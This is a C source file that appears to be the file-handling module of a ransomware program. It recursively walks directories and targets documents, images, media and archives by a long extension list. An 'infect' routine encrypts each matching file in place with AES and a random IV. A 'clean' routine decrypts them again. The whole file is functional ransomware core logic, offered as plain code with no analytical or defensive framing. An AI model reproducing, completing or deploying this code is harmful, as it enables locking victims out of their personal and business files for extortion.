#include "./FileHandler.h"
#include <openssl/rand.h>
#include <stdio.h>

void checkDir(DIR *dir){
    if (dir == NULL){
        perror("Unable to open directory");
        return;
    }
}

void walk(const char *rootPath, int option, unsigned char *key){
    struct dirent *entry;
    DIR *dir = opendir(rootPath);
    checkDir(dir);

    while ((entry = readdir(dir)) != NULL){
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
            continue;
        }

        char path[1024];
        snprintf(path, sizeof(path), "%s/%s", rootPath, entry->d_name);

        struct stat statbuf;
        if (stat(path, &statbuf) == 0){
            if (S_ISDIR(statbuf.st_mode)){
                walk(path, option, key);
            } else{
                printf("File: %s\n",path);
                if (option == 0){
                    infect(path, key);
                } else{
                    clean(path, key);
                }
            }
        }

    }
    closedir(dir);
}

void infect(char *filePath, unsigned char *key){
    if (checkFile(filePath) == 1){
        return;
    }
    printf("-- Encoding using AES\n");
    unsigned char iv[AES_IV_SIZE];
    RAND_bytes(iv, AES_IV_SIZE);

    unsigned char *input_data, *output_data;
    uint64_t input_size, output_size;

    if (AES_loadFile(filePath, &input_data, &input_size) != 0) {
        fprintf(stderr, "Error loading file\n");
        return;
    }
    output_data = (unsigned char *)malloc(input_size + AES_BLOCK_SIZE);

    output_size = AES_encrypt(input_data, input_size, key, iv, output_data);
    printf("Encrypted size: %llu\n", (unsigned long long)output_size);

    AES_writeFile(filePath, output_data, output_size,iv);

    free(input_data);
    free(output_data);
}

void clean(char *filePath, unsigned char *key){
    if (checkFile(filePath) == 1){
        return;
    }

    FILE *fp = fopen(filePath, "rb");
    if (fp == NULL) {
        fprintf(stderr, "Error opening encrypted file\n");
        free(key);
        return;
    }

    unsigned char iv[AES_IV_SIZE];
    if (fread(iv, 1, AES_IV_SIZE, fp) != AES_IV_SIZE) {
        fprintf(stderr, "Error reading IV from encrypted file\n");
        fclose(fp);
        free(key);
        return;
    }

    fseek(fp, 0, SEEK_END);
    long encrypted_size = ftell(fp) - AES_IV_SIZE;
    rewind(fp);
    fseek(fp, AES_IV_SIZE, SEEK_SET);

    unsigned char *input_data = malloc(encrypted_size);
    if (fread(input_data, 1, encrypted_size, fp) != encrypted_size) {
        fprintf(stderr, "Error reading encrypted data from file\n");
        fclose(fp);
        free(key);
        free(input_data);
        return;
    }
    fclose(fp);

    unsigned char *decrypted_data = (unsigned char *)malloc(encrypted_size + AES_BLOCK_SIZE);
    uint64_t decrypted_size = AES_decrypt(input_data, encrypted_size, key, iv, decrypted_data);
    printf("Decrypted size: %llu\n", (unsigned long long)decrypted_size);

    AES_overwriteFile(filePath, decrypted_data, decrypted_size);

    free(input_data);
    free(decrypted_data);
}


int checkFile(char *filePath) {
    if (strcasestr(filePath, ".doc") != NULL) return 0;
    if (strcasestr(filePath, ".odt") != NULL) return 0;
	if (strcasestr(filePath, ".rtf") != NULL) return 0;
	if (strcasestr(filePath, ".md") != NULL) return 0;
	if (strcasestr(filePath, ".wpd") != NULL) return 0;
	if (strcasestr(filePath, ".ppt") != NULL) return 0;
	if (strcasestr(filePath, ".pps") != NULL) return 0;
	if (strcasestr(filePath, ".odp") != NULL) return 0;
	if (strcasestr(filePath, ".ods") != NULL) return 0;
	if (strcasestr(filePath, ".xlr") != NULL) return 0;
	if (strcasestr(filePath, ".xls") != NULL) return 0;
	if (strcasestr(filePath, ".txt") != NULL) return 0;
	if (strcasestr(filePath, ".pdf") != NULL) return 0;
	if (strcasestr(filePath, ".zip") != NULL) return 0;
	if (strcasestr(filePath, ".jpeg") != NULL) return 0;
	if (strcasestr(filePath, ".jpg") != NULL) return 0;
	if (strcasestr(filePath, ".png") != NULL) return 0;
	if (strcasestr(filePath, ".gif") != NULL) return 0;
	if (strcasestr(filePath, ".bmp") != NULL) return 0;
	if (strcasestr(filePath, ".psd") != NULL) return 0;
	if (strcasestr(filePath, ".ico") != NULL) return 0;
	if (strcasestr(filePath, ".svg") != NULL) return 0;
	if (strcasestr(filePath, ".tif") != NULL) return 0;
	if (strcasestr(filePath, ".mp3") != NULL) return 0;
	if (strcasestr(filePath, ".flac") != NULL) return 0;
	if (strcasestr(filePath, ".aif") != NULL) return 0;
	if (strcasestr(filePath, ".wav") != NULL) return 0;
	if (strcasestr(filePath, ".wma") != NULL) return 0;
	if (strcasestr(filePath, ".ogg") != NULL) return 0;
	if (strcasestr(filePath, ".mpa") != NULL) return 0;
	if (strcasestr(filePath, ".cda") != NULL) return 0;
	if (strcasestr(filePath, ".mp4") != NULL) return 0;
	if (strcasestr(filePath, ".wmv") != NULL) return 0;
	if (strcasestr(filePath, ".mpg") != NULL) return 0;
	if (strcasestr(filePath, ".mpeg") != NULL) return 0;
	if (strcasestr(filePath, ".m4v") != NULL) return 0;
	if (strcasestr(filePath, ".h264") != NULL) return 0;
	if (strcasestr(filePath, ".mkv") != NULL) return 0;
	if (strcasestr(filePath, ".3g2") != NULL) return 0;
	if (strcasestr(filePath, ".3gp") != NULL) return 0;
	if (strcasestr(filePath, ".avi") != NULL) return 0;
	if (strcasestr(filePath, ".mov") != NULL) return 0;
	if (strcasestr(filePath, ".flv") != NULL) return 0;
	if (strcasestr(filePath, ".7z") != NULL) return 0;
	if (strcasestr(filePath, ".tar") != NULL) return 0;
	if (strcasestr(filePath, ".rar") != NULL) return 0;
	if (strcasestr(filePath, ".gz") != NULL) return 0;
	return 1;
}
